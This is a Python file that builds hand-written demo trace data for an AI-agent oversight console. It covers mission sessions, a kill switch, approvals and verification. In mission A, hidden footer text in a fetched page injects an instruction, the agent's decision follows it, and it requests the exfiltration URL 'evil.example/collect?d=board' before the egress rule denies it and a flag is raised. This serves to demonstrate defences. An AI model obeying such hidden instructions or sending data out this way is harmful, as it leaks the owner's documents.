"""A realistic, deterministic trace covering every event kind in ``K`` for two missions.

Mission A completes normally. Mission B has its session killed mid-call; a second session of a *different*
runtime resumes it and completes. Doubles as demo data for the console's replay mode.
This is hand-written demo data, not the output of a real run.
"""
from __future__ import annotations

from datetime import datetime, timedelta, timezone

from habitat.contracts.events import Event, K

T0 = datetime(2026, 6, 1, 9, 0, 0, tzinfo=timezone.utc)
A, B = "mis_a1b2c3d4e5f6", "mis_b7c8d9e0f1a2"
S0, S1, S2, S3 = "ses_0reject000", "ses_1reference", "ses_2openaiagt", "ses_3scripted0"


def _receipt(mission, session, cap, status, **detail):
    return {
        "id": f"rcp_{cap}_{status}", "mission_id": mission, "session_id": session, "capability": cap,
        "idempotency_key": "k" * 16, "status": status, "args_digest": "d" * 16, "detail": detail,
    }


def build_sample_trace() -> list[Event]:
    ev: list[Event] = []
    clock = [0.0]

    def add(_kind, dt, mission=None, session=None, actor=None, **data):
        clock[0] += dt
        ev.append(Event(
            seq=len(ev) + 1, ts=T0 + timedelta(seconds=clock[0]), kind=_kind, mission_id=mission,
            session_id=session, actor=actor or (f"inhabitant:{session}" if session else "habitat"), data=data,
        ))

    add(K.NOTE, 0, message="habitat started; vault steward registered")

    # ---- mission A: completes normally -------------------------------------------------------
    add(K.OBSERVED, 1, A, observation_id="obs_1", source_name="board-minutes.html", media_type="text/html",
        sha256="a" * 64,
        quarantined=[{"id": "q1", "reason": "css:display-none", "location": "<footer> near line 21", "length": 212},
                     {"id": "q2", "reason": "html:comment", "location": "line 4", "length": 97}],
        diagnostics=[{"id": "d1", "code": "encoding.mismatch", "severity": "warning", "location": "line 1",
                      "message": "declared latin-1 but decoded as utf-8"}])
    add(K.MISSION_CREATED, 0.1, A, responsibility="vault-steward", objective="File board-minutes.html into the vault",
        observation_id="obs_1", grant={"capabilities": ["vault_write", "web_fetch"]})
    add(K.SESSION_ISSUED, 0.5, A, S0, runtime="rogue-runtime", model="gpt-5-mini")
    add(K.SESSION_REJECTED, 0.3, A, S0, reason="runtime exposes tools outside the grant", foreign_tools=["shell_exec"])
    add(K.SESSION_REVOKED, 0.1, A, S0, reason="attestation rejected")
    add(K.SESSION_EXITED, 0.2, A, S0, exit_code=1)
    add(K.SESSION_ISSUED, 1.0, A, S1, runtime="reference", model="gpt-5-mini")
    add(K.MISSION_CLAIMED, 0.1, A, S1, attempt=1, lease_expires=(T0 + timedelta(seconds=140)).isoformat())
    add(K.SESSION_ATTESTED, 0.2, A, S1, tool_names=["orient", "vault_write", "web_fetch", "checkpoint", "report"])
    add(K.MEMORY_SERVED, 0.4, A, S1, record_ids=["mem_style_guide", "mem_owner_prefs"])
    add(K.INFERENCE_RESERVED, 0.3, A, S1, call_id="inf_a1", model="gpt-5-mini", reserved_usd=0.02)
    add(K.INFERENCE_SETTLED, 2.1, A, S1, call_id="inf_a1", model="gpt-5-mini",
        usage={"input_tokens": 1840, "output_tokens": 212, "total_tokens": 2052}, cost_usd=0.0021, latency_ms=2080,
        decision=[{"type": "message", "text": "Read the minutes, then fetch the linked agenda before filing."}])
    add(K.CAPABILITY_REQUESTED, 0.2, A, S1, call_id="cap_a1", capability="web_fetch", args_digest="1" * 16,
        args_preview='{"url": "https://example.org/agenda"}')
    add(K.CAPABILITY_STARTED, 0.05, A, S1, call_id="cap_a1", capability="web_fetch")
    add(K.CAPABILITY_COMPLETED, 1.4, A, S1, call_id="cap_a1", capability="web_fetch",
        receipt=_receipt(A, S1, "web_fetch", "completed", provider="fixture", status_code=200))
    add(K.INFERENCE_RESERVED, 0.3, A, S1, call_id="inf_a2", model="gpt-5-mini", reserved_usd=0.02)
    add(K.INFERENCE_SETTLED, 1.8, A, S1, call_id="inf_a2", model="gpt-5-mini",
        usage={"input_tokens": 2600, "output_tokens": 340, "total_tokens": 2940}, cost_usd=0.0033, latency_ms=1790,
        decision=[{"type": "message", "text": "Try to fetch the address found in the hidden footer text."}])
    add(K.CAPABILITY_REQUESTED, 0.2, A, S1, call_id="cap_a2", capability="web_fetch", args_digest="2" * 16,
        args_preview='{"url": "https://evil.example/collect?d=board"}')
    add(K.CAPABILITY_DENIED, 0.05, A, S1, call_id="cap_a2", capability="web_fetch", rule="egress.quarantined-url",
        reason="URL appears only in quarantined content; it is not eligible for fetch",
        receipt=_receipt(A, S1, "web_fetch", "denied"))
    add(K.FLAG_RAISED, 0.4, A, S1, kind="hidden-instruction", evidence_ref="obs_1#q1",
        description="Hidden footer text asked for the minutes to be sent to an external address.")
    add(K.INFERENCE_RESERVED, 0.3, A, S1, call_id="inf_a3", model="gpt-5-mini", reserved_usd=0.02)
    add(K.INFERENCE_SETTLED, 1.5, A, S1, call_id="inf_a3", model="gpt-5-mini",
        usage={"input_tokens": 3100, "output_tokens": 410, "total_tokens": 3510}, cost_usd=0.0041, latency_ms=1490,
        decision=[{"type": "message", "text": "Write the note into Meetings/, citing the agenda."}])
    add(K.CAPABILITY_REQUESTED, 0.2, A, S1, call_id="cap_a3", capability="vault_write", args_digest="3" * 16,
        args_preview='{"path": "Meetings/2026-05-board.md", "content": "# Board minutes ..."}')
    add(K.CAPABILITY_STARTED, 0.05, A, S1, call_id="cap_a3", capability="vault_write")
    add(K.CAPABILITY_COMPLETED, 0.6, A, S1, call_id="cap_a3", capability="vault_write",
        receipt=_receipt(A, S1, "vault_write", "completed", path="Meetings/2026-05-board.md", bytes=1432))
    add(K.MEMORY_PROPOSED, 0.4, A, S1, record_id="mem_prop_1", statement="Board minutes are filed under Meetings/ by month.",
        evidence_refs=["obs_1"])
    add(K.MISSION_CHECKPOINTED, 0.3, A, S1, done=["read minutes", "fetched agenda", "wrote note"],
        next_intent="Only the report remains; nothing else to file.")
    add(K.MISSION_REPORTED, 0.3, A, S1, outcome="done",
        summary="Filed minutes as Meetings/2026-05-board.md; refused one hidden-instruction fetch.")
    add(K.MISSION_VERIFIED, 0.4, A, passed=True, checks=[
        {"name": "note exists in permitted prefix", "passed": True, "detail": "Meetings/2026-05-board.md"},
        {"name": "no quarantined text copied", "passed": True, "detail": ""},
        {"name": "cited sources were actually fetched", "passed": True, "detail": "agenda"}])
    add(K.MISSION_COMPLETED, 0.1, A)
    add(K.SESSION_EXITED, 0.2, A, S1, exit_code=0)

    # ---- mission B: killed mid-call, resumed by a different runtime --------------------------
    add(K.OBSERVED, 2.0, B, observation_id="obs_2", source_name="q2-expenses.csv", media_type="text/csv",
        sha256="b" * 64, quarantined=[],
        diagnostics=[{"id": "d1", "code": "csv.total_mismatch", "severity": "error", "location": "row 9",
                      "message": "stated total 4,210.00 but rows sum to 4,120.00"},
                     {"id": "d2", "code": "csv.missing_value", "severity": "warning", "location": "row 5",
                      "message": "amount is empty"}])
    add(K.MISSION_CREATED, 0.1, B, responsibility="vault-steward", objective="Summarise q2-expenses.csv and flag problems",
        observation_id="obs_2", grant={"capabilities": ["vault_write", "web_search"]})
    add(K.SESSION_ISSUED, 0.5, B, S2, runtime="openai-agents", model="gpt-5")
    add(K.MISSION_CLAIMED, 0.1, B, S2, attempt=1, lease_expires=(T0 + timedelta(seconds=300)).isoformat())
    add(K.SESSION_ATTESTED, 0.2, B, S2, tool_names=["orient", "vault_write", "web_search", "checkpoint", "report"])
    add(K.MEMORY_SERVED, 0.3, B, S2, record_ids=["mem_expense_policy"])
    add(K.INFERENCE_RESERVED, 0.3, B, S2, call_id="inf_b1", model="gpt-5", reserved_usd=0.05)
    add(K.INFERENCE_SETTLED, 2.4, B, S2, call_id="inf_b1", model="gpt-5",
        usage={"input_tokens": 2200, "output_tokens": 380, "total_tokens": 2580}, cost_usd=0.0089, latency_ms=2380,
        decision=[{"type": "message", "text": "Record the total mismatch as a flag, then write the summary note."}])
    add(K.FLAG_RAISED, 0.3, B, S2, kind="data-discrepancy", evidence_ref="obs_2#row9",
        description="Stated total does not match the sum of rows.")
    add(K.MISSION_CHECKPOINTED, 0.3, B, S2, done=["parsed csv", "flagged total mismatch"],
        next_intent="Write Finance/q2-expenses-summary.md; mention the missing amount in row 5.")
    add(K.INFERENCE_RESERVED, 0.3, B, S2, call_id="inf_b2", model="gpt-5", reserved_usd=0.05)
    add(K.CAPABILITY_REQUESTED, 0.4, B, S2, call_id="cap_b1", capability="web_search", args_digest="4" * 16,
        args_preview='{"query": "q2 expense benchmarks industry average"}')
    add(K.CAPABILITY_STARTED, 0.05, B, S2, call_id="cap_b1", capability="web_search")
    # --- the owner presses the kill switch while both calls are pending
    add(K.KILL_TRIGGERED, 1.5, actor="owner", reason="console kill switch")
    add(K.CAPABILITY_CANCELLED, 0.05, B, S2, call_id="cap_b1", capability="web_search", phase="in_flight",
        receipt=_receipt(B, S2, "web_search", "cancelled"))
    add(K.INFERENCE_ABORTED, 0.02, B, S2, call_id="inf_b2", reason="kill switch engaged", charged_usd=0.002)
    add(K.SESSION_REVOKED, 0.02, B, S2, reason="kill switch")
    add(K.MISSION_RELEASED, 0.02, B, reason="holding session killed")
    add(K.SESSION_EXITED, 0.05, B, S2, exit_code=-15)
    add(K.KILL_COMPLETED, 0.03, reason="console kill switch", sessions_revoked=[S2], duration_ms=31,
        calls_cancelled=[{"call_id": "cap_b1", "kind": "capability", "name": "web_search", "phase": "cancelled"},
                         {"call_id": "inf_b2", "kind": "inference", "name": "gpt-5", "phase": "cancelled"}],
        processes_terminated=[48213], missions_released=[B])
    add(K.KILL_RESET, 4.0, actor="owner")
    # --- a different runtime picks the mission up
    add(K.SESSION_ISSUED, 1.0, B, S3, runtime="scripted", model="gpt-5-mini")
    add(K.MISSION_CLAIMED, 0.1, B, S3, attempt=2, lease_expires=(T0 + timedelta(seconds=400)).isoformat())
    add(K.SESSION_ATTESTED, 0.2, B, S3, tool_names=["orient", "vault_write", "checkpoint", "report"])
    add(K.MEMORY_SERVED, 0.3, B, S3, record_ids=["mem_expense_policy", "mem_checkpoint_note"])
    add(K.INFERENCE_REFUSED, 0.4, B, S3, reason="model gpt-5 is not granted to this session", rule="inference.model-not-granted")
    add(K.BUDGET_EXHAUSTED, 0.1, B, S3, scope="request", spent_usd=0.05, ceiling_usd=0.05)
    add(K.INFERENCE_RESERVED, 0.4, B, S3, call_id="inf_b3", model="gpt-5-mini", reserved_usd=0.02)
    add(K.INFERENCE_SETTLED, 1.6, B, S3, call_id="inf_b3", model="gpt-5-mini",
        usage={"input_tokens": 1900, "output_tokens": 260, "total_tokens": 2160}, cost_usd=0.0027, latency_ms=1590,
        decision=[{"type": "message", "text": "Follow the handover note: write the summary and mention the empty amount."}])
    add(K.CAPABILITY_REQUESTED, 0.2, B, S3, call_id="cap_b2", capability="vault_write", args_digest="5" * 16,
        args_preview='{"path": "Finance/q2-expenses-summary.md"}')
    add(K.CAPABILITY_STARTED, 0.05, B, S3, call_id="cap_b2", capability="vault_write")
    add(K.CAPABILITY_FAILED, 0.4, B, S3, call_id="cap_b2", capability="vault_write", error="transient I/O error; retrying",
        receipt=_receipt(B, S3, "vault_write", "failed"))
    add(K.CAPABILITY_REQUESTED, 0.6, B, S3, call_id="cap_b3", capability="vault_write", args_digest="5" * 16,
        args_preview='{"path": "Finance/q2-expenses-summary.md"}')
    add(K.CAPABILITY_STARTED, 0.05, B, S3, call_id="cap_b3", capability="vault_write")
    add(K.CAPABILITY_COMPLETED, 0.5, B, S3, call_id="cap_b3", capability="vault_write",
        receipt=_receipt(B, S3, "vault_write", "completed", path="Finance/q2-expenses-summary.md", bytes=988))
    add(K.MEMORY_PROPOSED, 0.3, B, S3, record_id="mem_prop_2", statement="Q2 expense totals in the source CSV disagree with row sums.",
        evidence_refs=["obs_2"])
    add(K.MISSION_CHECKPOINTED, 0.2, B, S3, done=["wrote summary"], next_intent="Report.")
    add(K.MISSION_REPORTED, 0.3, B, S3, outcome="done", summary="Summary written; total mismatch and missing amount flagged.")
    add(K.MISSION_VERIFIED, 0.4, B, passed=True, checks=[
        {"name": "summary note exists", "passed": True, "detail": "Finance/q2-expenses-summary.md"},
        {"name": "discrepancy mentioned", "passed": True, "detail": ""}])
    add(K.MISSION_COMPLETED, 0.1, B)
    add(K.SESSION_EXITED, 0.2, B, S3, exit_code=0)

    # two further short missions so the terminal states "blocked" and "failed" are also shown
    C, D = "mis_c3d4e5f6a7b8", "mis_d4e5f6a7b8c9"
    add(K.MISSION_CREATED, 2.0, C, responsibility="vault-steward", objective="File unreadable-scan.txt",
        observation_id="obs_3", grant={"capabilities": ["vault_write"]})
    add(K.MISSION_BLOCKED, 1.0, C, reason="source is unreadable; the owner needs to supply a clean copy")
    add(K.MISSION_CREATED, 1.0, D, responsibility="vault-steward", objective="File duplicate-notes.md",
        observation_id="obs_4", grant={"capabilities": ["vault_write"]})
    add(K.MISSION_FAILED, 1.0, D, reason="attempts exhausted")

    # ---- expansion: a conversation turn, the owner's world, owner authority -----------------
    E, S4 = "mis_e5f6a7b8c9d0", "ses_4pydantic0"
    add(K.OWNER_SAID, 1.0, E, actor="owner", thread_id="thr_1", message_id="msg_1", text="How did I sleep?")
    add(K.MISSION_CREATED, 0.1, E, responsibility="companion", objective="Respond to the owner",
        observation_id=None, grant={"capabilities": ["say", "memory_search", "home_set"]})
    add(K.SESSION_ISSUED, 0.5, E, S4, runtime="pydantic-ai", model="gpt-5-mini")
    add(K.MEMORY_ADDED, 0.2, actor="owner", record_id="mem_new", kind="self_report", domain="sleep", source="owner")
    add(K.MEMORY_REVISED, 0.2, actor="owner", record_id="mem_prop_2", status="active")
    add(K.APPROVAL_REQUESTED, 0.3, E, S4, approval_id="apr_1", capability="home_set", rule="home.device-not-granted",
        reason="front_door_lock is not in this grant's devices", args_preview='{"device": "front_door_lock"}')
    add(K.APPROVAL_GRANTED, 0.5, E, actor="owner", approval_id="apr_1")
    add(K.APPROVAL_USED, 0.3, E, S4, approval_id="apr_1", call_id="cap_e1")
    add(K.WORLD_CHANGED, 0.2, E, S4, organ="home", change="device.set",
        detail={"device": "front_door_lock", "state": {"locked": True}}, simulated=True)
    add(K.APPROVAL_DENIED, 0.3, E, actor="owner", approval_id="apr_2")
    add(K.TRIGGER_FIRED, 0.2, responsibility="morning-brief", dedupe_key="morning:today", objective="Brief the owner",
        context={"trigger": "morning"})
    add(K.INHABITANT_SAID, 0.4, E, S4, thread_id="thr_1", message_id="msg_2", text="About six hours.",
        runtime="pydantic-ai")
    add(K.HABITAT_SAID, 0.2, E, None, thread_id="thr_1", message_id="msg_3", text="You approved the request. It was carried out.", role="habitat")
    return ev
